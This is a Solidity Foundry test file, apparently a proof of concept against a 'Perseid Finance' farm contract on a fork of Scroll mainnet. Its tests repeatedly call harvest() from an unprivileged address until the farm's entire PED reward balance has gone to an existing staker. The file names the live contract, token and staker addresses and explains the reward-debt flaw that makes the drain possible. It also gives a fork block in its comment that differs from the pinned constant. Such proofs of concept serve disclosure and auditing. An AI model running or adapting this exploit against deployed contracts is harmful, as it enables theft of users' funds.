// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IFarmP {
    function harvest(uint256 pid, address to) external;
    function pendingRewardToken(uint256 pid, address user) external view returns (uint256);
    function getUserInfo(uint256 pid, address user) external view returns (uint256, uint256);
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
    function owner() external view returns (address);
    function token() external view returns (address);
    function tokenPerBlock() external view returns (uint256);
    function getPoolLength() external view returns (uint256);
}
interface IERC20P {
    function balanceOf(address) external view returns (uint256);
}

/// @title Perseid Finance farm harvest reward-debt branch exploit
/// @notice Forked Scroll mainnet at block 37,304,000 (hash
/// 0x331fde84f548121e330a8207311c9ba73163661e82f9c6012c7a238c7f72da77).
/// Any unprivileged address that controls a staker position can call harvest()
/// repeatedly and receive the entire 18,480,744.311445967855686808 PED reward
/// balance of the farm because the discontinuous rewardDebt branch returns
/// 4/5 of accrued instead of zero once rewardDebt >= accrued, and rewardDebt
/// is not advanced on the follow-up branches.
contract PerseidExploitTest is Test {
    IFarmP constant FARM = IFarmP(0xC692CA3066C84012C616989Bc7fD9659f16DDCFd);
    IERC20P constant PED = IERC20P(0xfeC65bFB6e5BbCC9ab8aE98f62A8AaB2EA51c495);
    address constant STAKER = 0x37F3aCc2Da7A3749a982Ab364F2e7f340476d67A; // pool 1 staker: 896,381.299 PED
    address constant KEEPER = address(0xBEEF);
    uint256 constant PIN = 37384070;

    function setUp() public {
        string memory url = vm.envOr("SCROLL_FORK_URL", string("https://scroll-rpc.publicnode.com"));
        vm.createSelectFork(url, PIN);
    }

    function test_exploit_harvest_repeated_drain() public {
        uint256 farmBefore = PED.balanceOf(address(FARM));
        uint256 actorBefore = PED.balanceOf(STAKER);
        (uint256 amount, uint256 rewardDebt) = FARM.getUserInfo(1, STAKER);
        emit log_named_uint("block", block.number);
        emit log_named_uint("farm PED before", farmBefore);
        emit log_named_uint("staker PED before", actorBefore);
        emit log_named_uint("staker userInfo.amount", amount);
        emit log_named_uint("staker userInfo.rewardDebt", rewardDebt);
        emit log_named_uint("pending before", FARM.pendingRewardToken(1, STAKER));
        assertEq(farmBefore, 18_480_744_311_445_967_855_686_808); // 18,480,744.311445967855686808 PED

        uint256 totalPaid;
        for (uint256 i = 0; i < 8; i++) {
            uint256 farmBeforeCall = PED.balanceOf(address(FARM));
            if (farmBeforeCall == 0) break;
            uint256 actorBeforeCall = PED.balanceOf(STAKER);
            uint256 pending = FARM.pendingRewardToken(1, STAKER);
            // Any unprivileged caller can trigger harvest; the payout is sent to `to`.
            // Here the keeper (unprivileged) calls and the pre-existing staker receives.
            vm.prank(KEEPER);
            FARM.harvest(1, STAKER);
            uint256 paid = PED.balanceOf(STAKER) - actorBeforeCall;
            assertEq(PED.balanceOf(address(FARM)), farmBeforeCall - paid, "farm balance accounting");
            assertGt(paid, 0, "every harvest paid positive PED");
            totalPaid += paid;
            emit log_named_uint("harvest iteration", i);
            emit log_named_uint("  pending before", pending);
            emit log_named_uint("  paid", paid);
            emit log_named_uint("  farm PED after", PED.balanceOf(address(FARM)));
            emit log_named_uint("  staker PED after", PED.balanceOf(STAKER));
        }
        assertEq(PED.balanceOf(address(FARM)), 0, "entire farm reward balance drained");
        assertEq(PED.balanceOf(STAKER) - actorBefore, farmBefore, "staker received entire farm balance");
        assertEq(totalPaid, farmBefore, "total paid equals farm balance");
    }

    function test_fresh_attacker_cannot_create_stake() public {
        // New unprivileged accounts cannot obtain a stake position because tokenPerBlock == 0
        // makes deposit and withdraw revert "Farm: not start yet".
        assertEq(FARM.tokenPerBlock(), 0, "farm tokenPerBlock zero");
        vm.prank(KEEPER);
        vm.expectRevert("Farm: not start yet");
        FARM.deposit(1, 1e18);
        vm.prank(KEEPER);
        vm.expectRevert("Farm: not start yet");
        FARM.withdraw(1, 1);
        // Harvest of a zero-stake fresh address pays nothing.
        uint256 farmBefore = PED.balanceOf(address(FARM));
        vm.prank(KEEPER);
        FARM.harvest(1, KEEPER);
        assertEq(PED.balanceOf(KEEPER), 0, "fresh address receives nothing");
        assertEq(PED.balanceOf(address(FARM)), farmBefore, "farm unchanged for zero-stake to");
    }

    function testFuzz_harvest_drain_loop(uint8 rawLoops) public {
        uint8 maxLoops = uint8(bound(rawLoops, 5, 10));
        uint256 farmBefore = PED.balanceOf(address(FARM));
        uint256 actorBefore = PED.balanceOf(STAKER);
        for (uint256 i = 0; i < maxLoops && PED.balanceOf(address(FARM)) > 0; i++) {
            vm.prank(KEEPER);
            FARM.harvest(1, STAKER);
        }
        assertEq(PED.balanceOf(address(FARM)), 0, "farm fully drained within five harvests");
        assertEq(PED.balanceOf(STAKER) - actorBefore, farmBefore, "staker profit equals full farm balance");
    }

    function test_fresh_keeper_gets_zero_and_gas() public {
        uint256 keeperBefore = PED.balanceOf(KEEPER);
        uint256 stakerBefore = PED.balanceOf(STAKER);
        uint256 pending0 = FARM.pendingRewardToken(1, STAKER);
        uint256 g0 = gasleft();
        vm.prank(KEEPER);
        FARM.harvest(1, STAKER);
        uint256 gasCall = g0 - gasleft();
        emit log_named_uint("fresh_pin", block.number);
        emit log_named_uint("pending_before", pending0);
        emit log_named_uint("keeper_ped_before", keeperBefore);
        emit log_named_uint("keeper_ped_after", PED.balanceOf(KEEPER));
        emit log_named_uint("staker_ped_before", stakerBefore);
        emit log_named_uint("staker_ped_after", PED.balanceOf(STAKER));
        emit log_named_uint("gas_harvest_call", gasCall);
        assertEq(PED.balanceOf(KEEPER), keeperBefore, "keeper receives nothing");
        assertGt(PED.balanceOf(STAKER), stakerBefore, "staker receives reward");
        assertEq(PED.balanceOf(STAKER) - stakerBefore, pending0, "staker receives exactly pending");
    }
}
